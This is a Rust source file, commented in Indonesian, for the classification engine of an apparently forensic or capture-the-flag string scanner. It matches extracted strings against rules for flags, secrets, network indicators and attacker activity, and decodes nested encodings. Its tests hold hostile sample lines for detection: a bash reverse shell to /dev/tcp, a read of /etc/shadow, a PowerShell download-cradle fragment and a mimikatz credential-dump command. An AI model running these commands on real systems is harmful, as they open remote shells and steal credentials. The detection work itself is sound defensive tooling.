//! Mesin klasifikasi: string masuk, temuan per rule keluar.

use crate::decode::{self, Decoder};
use crate::rules::{builtin_rules, section_index, Features, Gate, RuleDef, Check};
use crate::scan::{is_printable, Enc, Sink};
use aho_corasick::{AhoCorasick, AhoCorasickKind, MatchKind};
use regex::bytes::{Regex, RegexBuilder};
use rustc_hash::FxHashMap;
use std::sync::OnceLock;

/// Batas nilai unik per rule per worker, supaya dump penuh sampah tidak menghabiskan RAM.
const MAX_UNIQUE: usize = 300_000;
const MAX_VALUE: usize = 16 << 10;
const MAX_PREVIEW: usize = 512;
const MAX_DEPTH: u8 = 2;
/// Panjang string terpendek yang dicek gate; lebih pendek dari ini tidak ada rule yang cocok.
const MIN_GATED: usize = 6;

pub struct Rule {
    pub section: usize,
    pub label: String,
    pattern: String,
    regex: OnceLock<Regex>,
    gate: Option<Gate>,
    check: Option<Check>,
    decoder: Decoder,
    need_decoded: bool,
    pub noise: &'static [&'static str],
    trim: bool,
    block_end: Option<&'static str>,
    pub uncapped: bool,
    /// Rule tanpa regex yang menampilkan string utuh (`--keyword`).
    whole_string: bool,
    /// Tetap dijalankan untuk memicu decode, tetapi hasilnya tidak dicatat.
    hidden: bool,
}

fn compile(pattern: &str) -> Result<Regex, regex::Error> {
    RegexBuilder::new(pattern).unicode(false).size_limit(64 << 20).dfa_size_limit(1 << 20).build()
}

impl Rule {
    fn from_def(d: RuleDef) -> Self {
        let uncapped = d.section == "flag";
        Rule {
            section: section_index(d.section),
            label: d.label.to_string(),
            pattern: d.re.to_string(),
            regex: OnceLock::new(),
            gate: d.gate,
            check: d.check,
            decoder: d.decoder,
            need_decoded: d.need_decoded,
            noise: d.noise,
            trim: d.trim,
            block_end: d.block_end,
            uncapped,
            whole_string: false,
            hidden: false,
        }
    }

    pub fn custom(section: &str, label: &str, pattern: &str) -> Result<Self, String> {
        let re = compile(pattern).map_err(|e| format!("regex tidak valid `{pattern}`: {e}"))?;
        let regex = OnceLock::new();
        let _ = regex.set(re);
        Ok(Rule {
            section: section_index(section),
            label: label.to_string(),
            pattern: pattern.to_string(),
            regex,
            gate: None,
            check: None,
            decoder: Decoder::None,
            need_decoded: false,
            noise: &[],
            trim: false,
            block_end: None,
            uncapped: section == "flag" || section == "flag-fragment",
            whole_string: false,
            hidden: false,
        })
    }

    pub fn keyword(word: &str) -> Self {
        Rule {
            section: section_index("keyword"),
            label: word.to_string(),
            pattern: String::new(),
            regex: OnceLock::new(),
            gate: None,
            check: None,
            decoder: Decoder::None,
            need_decoded: false,
            noise: &[],
            trim: false,
            block_end: None,
            uncapped: false,
            whole_string: true,
            hidden: false,
        }
    }

    pub fn regex(&self) -> &Regex {
        self.regex.get_or_init(|| compile(&self.pattern).expect("regex bawaan"))
    }
}

/// Satu input rule tambahan: rule + literal pemicu. Tanpa literal berarti selalu dijalankan.
pub struct Extra {
    pub rule: Rule,
    pub lits: Vec<String>,
}

pub struct Engine {
    pub rules: Vec<Rule>,
    ac: Option<AhoCorasick>,
    pat_rules: Vec<Vec<u32>>,
    gated: Vec<u32>,
    always: Vec<u32>,
    min_lit: usize,
    auto_decode: bool,
}

impl Engine {
    pub fn new(extras: Vec<Extra>, enabled: impl Fn(&str) -> bool, auto_decode: bool) -> Self {
        let mut rules = vec![];
        let mut gated = vec![];
        let mut always = vec![];
        let mut lit_map: FxHashMap<String, Vec<u32>> = FxHashMap::default();

        for def in builtin_rules() {
            // Decoder tetap jalan walau section-nya tidak diminta: isi base64/hex
            // harus tetap dipindai ulang oleh rule yang diminta.
            let shown = enabled(def.section);
            let decodes = auto_decode && !matches!(def.decoder, Decoder::None | Decoder::Base64Magic);
            if !shown && !decodes {
                continue;
            }
            let id = rules.len() as u32;
            if def.lits.is_empty() {
                gated.push(id);
            }
            for lit in def.lits {
                lit_map.entry(lit.to_string()).or_default().push(id);
            }
            let mut rule = Rule::from_def(def);
            rule.hidden = !shown;
            rules.push(rule);
        }
        for extra in extras {
            let id = rules.len() as u32;
            if extra.lits.is_empty() {
                always.push(id);
            }
            for lit in extra.lits {
                lit_map.entry(lit.to_ascii_lowercase()).or_default().push(id);
            }
            rules.push(extra.rule);
        }

        let (lits, pat_rules): (Vec<String>, Vec<Vec<u32>>) = lit_map.into_iter().unzip();
        let min_lit = lits.iter().map(String::len).min().unwrap_or(usize::MAX);
        let ac = (!lits.is_empty()).then(|| {
            AhoCorasick::builder()
                .ascii_case_insensitive(true)
                .match_kind(MatchKind::Standard)
                .kind(Some(AhoCorasickKind::DFA))
                .build(&lits)
                .expect("literal rule")
        });
        Engine { rules, ac, pat_rules, gated, always, min_lit, auto_decode }
    }

    pub fn classify(&self, st: &mut Worker, s: &[u8], ctx: &Ctx) {
        st.generation += 1;
        let generation = st.generation;
        let mut todo = std::mem::take(&mut st.todo);
        todo.clear();

        if s.len() >= self.min_lit {
            if let Some(ac) = &self.ac {
                for m in ac.find_overlapping_iter(s) {
                    for &r in &self.pat_rules[m.pattern().as_usize()] {
                        if st.seen[r as usize] != generation {
                            st.seen[r as usize] = generation;
                            todo.push(r);
                        }
                    }
                }
            }
        }

        let features = (s.len() >= MIN_GATED).then(|| Features::of(s));
        if let Some(f) = &features {
            for &r in &self.gated {
                if self.rules[r as usize].gate.is_some_and(|g| g(f)) {
                    todo.push(r);
                }
            }
        }
        todo.extend_from_slice(&self.always);

        for &r in &todo {
            let rule = &self.rules[r as usize];
            // Rule ber-literal bisa punya gate tambahan.
            if let (Some(g), Some(f)) = (rule.gate, &features) {
                if !g(f) {
                    continue;
                }
            } else if rule.gate.is_some() && features.is_none() {
                continue;
            }
            self.apply(r as usize, rule, st, s, ctx);
        }
        if st.todo.capacity() < todo.capacity() {
            st.todo = todo;
        }
    }

    fn apply(&self, id: usize, rule: &Rule, st: &mut Worker, s: &[u8], ctx: &Ctx) {
        if rule.whole_string {
            st.agg.add(id, s, ctx.offset, ctx.enc, ctx.via, None, rule.uncapped);
            return;
        }
        let mut pos = 0;
        while pos <= s.len() {
            let Some(m) = rule.regex().find_at(s, pos) else { break };
            let (a, b) = (m.start(), m.end());
            pos = if b > a { b } else { b + 1 };
            if rule.check.is_some_and(|c| !c(s, a, b)) {
                continue;
            }
            let mut value = &s[a..b];
            if rule.trim {
                value = trim_punct(value);
            }
            let block;
            if let (Some(end), Some(raw)) = (rule.block_end, ctx.raw) {
                block = capture_block(&raw[a..], end);
                value = &block;
            }

            let decoded = if self.auto_decode || rule.need_decoded { decode::decode(rule.decoder, value) } else { None };
            if rule.need_decoded && decoded.is_none() {
                continue;
            }
            let offset = ctx.offset + a as u64 * ctx.scale;
            let preview = decoded.as_deref().map(|d| &d[..d.len().min(MAX_PREVIEW)]);
            if !rule.hidden {
                st.agg.add(id, value, offset, ctx.enc, ctx.via, preview, rule.uncapped);
            }

            if let Some(text) = decoded {
                if self.auto_decode && ctx.depth < MAX_DEPTH {
                    let inner = Ctx { offset, scale: 0, enc: ctx.enc, via: Some(rule.decoder.name()), raw: None, depth: ctx.depth + 1 };
                    for line in text.split(|&c| !is_printable(c)).filter(|l| l.len() >= 4) {
                        self.classify(st, line, &inner);
                    }
                }
            }
        }
    }
}

fn trim_punct(mut v: &[u8]) -> &[u8] {
    while let [head @ .., last] = v {
        if matches!(last, b'.' | b',' | b';' | b':' | b')' | b']' | b'\'' | b'"' | b'!' | b'?') {
            v = head;
        } else {
            break;
        }
    }
    v
}

/// Menangkap blok PEM dari data mentah sampai penanda akhir atau karakter asing.
fn capture_block(raw: &[u8], end: &str) -> Vec<u8> {
    let raw = &raw[..raw.len().min(MAX_VALUE)];
    let limit = raw.iter().position(|&b| !(is_printable(b) || b == b'\n' || b == b'\r')).unwrap_or(raw.len());
    let raw = &raw[..limit];
    let stop = match memchr::memmem::find(raw, end.as_bytes()) {
        Some(p) => {
            let after = p + end.len();
            let tail = raw[after..].iter().position(|&b| b == b'\n' || b == b'\r').unwrap_or(raw.len() - after);
            after + tail
        }
        None => raw.len(),
    };
    raw[..stop].to_vec()
}

#[derive(Clone, Copy)]
pub struct Ctx<'a> {
    pub offset: u64,
    /// Byte per karakter di file: 1 ASCII, 2 UTF-16, 0 untuk teks hasil decode.
    pub scale: u64,
    pub enc: Enc,
    pub via: Option<&'a str>,
    pub raw: Option<&'a [u8]>,
    pub depth: u8,
}

pub struct Entry {
    pub first: u64,
    pub count: u64,
    pub encs: u8,
    pub via: Option<Box<str>>,
    pub decoded: Option<Box<[u8]>>,
}

#[derive(Default)]
pub struct Aggregate {
    pub maps: Vec<FxHashMap<Box<[u8]>, Entry>>,
    pub dropped: Vec<u64>,
}

impl Aggregate {
    pub fn new(rules: usize) -> Self {
        Aggregate {
            maps: (0..rules).map(|_| FxHashMap::default()).collect(),
            dropped: vec![0; rules],
        }
    }

    #[allow(clippy::too_many_arguments)]
    pub fn add(&mut self, rule: usize, value: &[u8], offset: u64, enc: Enc, via: Option<&str>, decoded: Option<&[u8]>, uncapped: bool) {
        let value = &value[..value.len().min(MAX_VALUE)];
        let map = &mut self.maps[rule];
        if let Some(e) = map.get_mut(value) {
            e.count += 1;
            e.encs |= enc as u8;
            e.first = e.first.min(offset);
            return;
        }
        if map.len() >= MAX_UNIQUE && !uncapped {
            self.dropped[rule] += 1;
            return;
        }
        map.insert(
            value.into(),
            Entry { first: offset, count: 1, encs: enc as u8, via: via.map(Into::into), decoded: decoded.map(Into::into) },
        );
    }

    /// Dipakai pemburu flag: lewati kalau hit yang sama sudah dicatat classifier.
    pub fn add_once(&mut self, rule: usize, value: &[u8], offset: u64, enc: Enc, via: &str) {
        if self.maps[rule].get(value).is_some_and(|e| e.first == offset) {
            return;
        }
        self.add(rule, value, offset, enc, Some(via), None, true);
    }

    pub fn merge(&mut self, other: Aggregate, rules: &[Rule]) {
        for (i, map) in other.maps.into_iter().enumerate() {
            self.dropped[i] += other.dropped[i];
            for (k, v) in map {
                let full = self.maps[i].len() >= MAX_UNIQUE * 4 && !rules[i].uncapped;
                match self.maps[i].get_mut(&k) {
                    Some(e) => {
                        e.count += v.count;
                        e.encs |= v.encs;
                        e.first = e.first.min(v.first);
                    }
                    None if full => self.dropped[i] += v.count,
                    None => {
                        self.maps[i].insert(k, v);
                    }
                }
            }
        }
    }
}

#[derive(Default, Clone, Copy)]
pub struct Stats {
    pub ascii: u64,
    pub utf16: u64,
}

pub struct Worker {
    pub agg: Aggregate,
    pub stats: Stats,
    seen: Vec<u64>,
    generation: u64,
    todo: Vec<u32>,
}

impl Worker {
    pub fn new(rules: usize) -> Self {
        Worker { agg: Aggregate::new(rules), stats: Stats::default(), seen: vec![0; rules], generation: 0, todo: Vec::new() }
    }
}

/// Menghubungkan ekstraktor ke classifier.
pub struct Classifier<'a> {
    pub engine: &'a Engine,
    pub worker: &'a mut Worker,
}

impl Sink for Classifier<'_> {
    #[inline]
    fn on_string(&mut self, s: &[u8], offset: u64, enc: Enc, raw: Option<&[u8]>) {
        match enc {
            Enc::Ascii => self.worker.stats.ascii += 1,
            _ => self.worker.stats.utf16 += 1,
        }
        let scale = if enc == Enc::Ascii { 1 } else { 2 };
        self.engine.classify(self.worker, s, &Ctx { offset, scale, enc, via: None, raw, depth: 0 });
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn hits(input: &[u8]) -> Vec<(String, String, String)> {
        let engine = Engine::new(vec![], |_| true, true);
        let mut w = Worker::new(engine.rules.len());
        engine.classify(&mut w, input, &Ctx { offset: 0, scale: 1, enc: Enc::Ascii, via: None, raw: Some(input), depth: 0 });
        let mut out = vec![];
        for (i, map) in w.agg.maps.iter().enumerate() {
            for k in map.keys() {
                let section = crate::rules::SECTIONS[engine.rules[i].section].id;
                out.push((section.to_string(), engine.rules[i].label.clone(), String::from_utf8_lossy(k).into_owned()));
            }
        }
        out
    }

    fn has(input: &str, section: &str, value: &str) {
        let got = hits(input.as_bytes());
        assert!(got.iter().any(|h| h.0 == section && h.2 == value), "{input}: {section}={value} tidak ketemu\n{got:#?}");
    }

    fn hasnt(input: &str, section: &str) {
        let got = hits(input.as_bytes());
        assert!(!got.iter().any(|h| h.0 == section), "{input}: {section} seharusnya kosong\n{got:#?}");
    }

    #[test]
    fn flags() {
        has("xx picoCTF{h3ll0_w0rld} yy", "flag", "picoCTF{h3ll0_w0rld}");
        has("HTB{s0me_flag}", "flag", "HTB{s0me_flag}");
        has("COMPFEST16{abc}", "flag", "COMPFEST16{abc}");
        has("LolCon{m3m_f0r3ns1c5}", "flag-like", "LolCon{m3m_f0r3ns1c5}");
        hasnt("foo{bar_baz}", "flag-like");
    }

    #[test]
    fn secrets() {
        has("password=hunter2", "password", "password=hunter2");
        has(r#""db_password": "s3cr3t!""#, "password", r#"db_password": "s3cr3t!"#);
        hasnt("password=%s", "password");
        hasnt("password: null", "password");
        hasnt("vkCmdBeginRenderPass: Invalid", "password");
        hasnt("--password must be set", "password");
        hasnt("spwd.struct_spwd: Results of the call", "password");
        has("Password: W1nd0wsP4ss", "password", "Password: W1nd0wsP4ss");
        has("password: letmein", "password", "password: letmein");
        has("adminPassword=abc123", "password", "adminPassword=abc123");
        hasnt("token::L_YYEOF", "secret");
        has("api_key=abcd1234efgh", "secret", "api_key=abcd1234efgh");
        hasnt("sk-ssh-ed25519-cert-v01", "api-token");
        has("ftp://admin:p4ss@10.0.0.2/x", "password", "ftp://admin:p4ss@10.0.0.2");
        has("AKIAIOSFODNN7EXAMPLE", "api-token", "AKIAIOSFODNN7EXAMPLE");
        has("root:$6$saltsalt$abcdefghijklmnop:19000:0:99999:7:::", "pw-hash", "root:$6$saltsalt$abcdefghijklmnop");
        has("Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::", "pw-hash",
            "Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::");
        has("123456-123456-123456-123456-123456-123456-123456-123456", "disk-wifi", "123456-123456-123456-123456-123456-123456-123456-123456");
    }

    #[test]
    fn network() {
        has("see https://evil.example.com/a?b=c.", "url", "https://evil.example.com/a?b=c");
        hasnt("http://schemas.microsoft.com/x", "domain");
        has("connect 8.8.8.8:53 now", "ip", "8.8.8.8:53");
        has("192.168.1.10", "ip", "192.168.1.10");
        hasnt("version 1.2.3.4", "ip");
        hasnt("2.1.0.0", "ip");
        has("2.5.29.14", "ip-weak", "2.5.29.14");
        has("8.8.8.8", "ip", "8.8.8.8");
        has("1.1.1.1", "ip", "1.1.1.1");
        hasnt("26:3c:b3:55:3a:a8:92:21", "ipv6");
        hasnt("26:3c:b3:55:3a:a8:92:21", "mac");
        hasnt("1.2.3.4.5", "ip");
        hasnt("10.0.19041.1", "ip");
        has("fe80::1ff:fe23:4567:890a", "ipv6", "fe80::1ff:fe23:4567:890a");
        hasnt("std::vector::size", "ipv6");
        has("aa:bb:cc:dd:ee:01", "mac", "aa:bb:cc:dd:ee:01");
        has("mail bob@evil.co.id ok", "email", "bob@evil.co.id");
        has("c2.evil-domain.xyz", "domain", "c2.evil-domain.xyz");
        hasnt("bob@evil.xyz", "domain");
        hasnt("System.Net.Sockets", "domain");
    }

    #[test]
    fn system() {
        has(r"C:\Users\bob\Desktop\flag.txt", "user-path", r"C:\Users\bob\Desktop\flag.txt");
        has(r"HKLM\SOFTWARE\Evil\Key", "registry", r"HKLM\SOFTWARE\Evil\Key");
        has("S-1-5-21-1111111-2222222-3333333-1001", "account", "S-1-5-21-1111111-2222222-3333333-1001");
        has("root:x:0:0:root:/root:/bin/bash", "account", "root:x:0:0:root:/root:/bin/bash");
        hasnt(r"A:\$yr", "win-path");
        has(r"\\fileserver\share\loot.zip", "unc", r"\\fileserver\share\loot.zip");
        hasnt(r"\\b\c\g\h", "unc");
        has("HOSTNAME=victim-pc", "env", "HOSTNAME=victim-pc");
        has("Linux version 5.15.0-91-generic (buildd@lcy02)", "os", "Linux version 5.15.0-91-generic (buildd@lcy02)");
    }

    #[test]
    fn activity() {
        has("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "revshell", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
        has("sudo cat /etc/shadow", "shell", "sudo cat /etc/shadow");
        hasnt("su de unu mese", "shell");
        hasnt("export section ended prematurely", "shell");
        hasnt("nano seconds", "shell");
        has("cat /root/flag.txt", "shell", "cat /root/flag.txt");
        has("IEX (New-Object Net.WebClient)", "powershell", "IEX (New-Object Net.WebClient)");
        hasnt("IEX Data Analytics LLC", "powershell");
        hasnt("Select Nearest Waypoint from the route", "sql");
        has("select * from users ;", "sql", "select * from users ;");
        has("sekurlsa::logonpasswords", "malware", "sekurlsa::logonpasswords");
        has("SELECT user, pass FROM accounts WHERE id=1", "sql", "SELECT user, pass FROM accounts WHERE id=1");
        has("mysql://root:toor@db:3306/app", "db-conn", "mysql://root:toor@db:3306/app");
    }

    #[test]
    fn decoders_recurse_into_sections() {
        // base64("flag{b4se64_in_memory}")
        has("ZmxhZ3tiNHNlNjRfaW5fbWVtb3J5fQ==", "flag", "flag{b4se64_in_memory}");
        // hex("flag{hex_in_memory}")
        has("666c61677b6865785f696e5f6d656d6f72797d", "flag", "flag{hex_in_memory}");
        // base64(base64("flag{double_b64}"))
        has("Wm14aFozdGtiM1ZpYkdWZllqWTBmUT09", "flag", "flag{double_b64}");
        has("%66%6c%61%67%7b%75%72%6c%7d", "flag", "flag{url}");
    }

    #[test]
    fn pem_block_spans_lines() {
        let pem = b"-----BEGIN RSA PRIVATE KEY-----\nMIIabc\ndef\n-----END RSA PRIVATE KEY-----\nrest";
        let first_line = &pem[..31];
        let engine = Engine::new(vec![], |_| true, true);
        let mut w = Worker::new(engine.rules.len());
        engine.classify(&mut w, first_line, &Ctx { offset: 0, scale: 1, enc: Enc::Ascii, via: None, raw: Some(pem), depth: 0 });
        let found = w.agg.maps.iter().flat_map(|m| m.keys()).any(|k| k.ends_with(b"-----END RSA PRIVATE KEY-----"));
        assert!(found);
    }
}
